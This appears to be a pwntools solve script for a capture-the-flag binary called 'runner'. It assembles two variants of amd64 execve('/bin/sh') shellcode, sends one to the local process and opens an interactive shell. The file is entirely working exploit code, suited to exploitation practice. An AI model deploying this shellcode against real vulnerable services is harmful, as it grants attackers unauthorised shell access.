from pwn import *

p = process("./runner")
context.arch = "amd64"

# pause()

# rax 3b
# rsi 0
# rdx 0
# rdi something that points to /bin/sh\x00

binsh = u64(b'/bin/sh\x00')

# don't use shellcraft
payload = asm(f"""
mov rax, {binsh}
push rax
mov rax, 0x3b
mov rsi, 0
mov rdx, 0	
mov rdi, rsp
syscall				
""")

shellcode0 = asm('''

mov rax, 0x0068732f6e69622f /* push '/bin/sh\x00'*/
push rax
                
mov rdi, rsp

mov rax, 0x3b
mov rsi, 0
mov rdx, 0
syscall     

''')

# p.sendline(shellcode0)
p.sendline(payload)

# p.sendlineafter(b"that\n", payload)

p.interactive()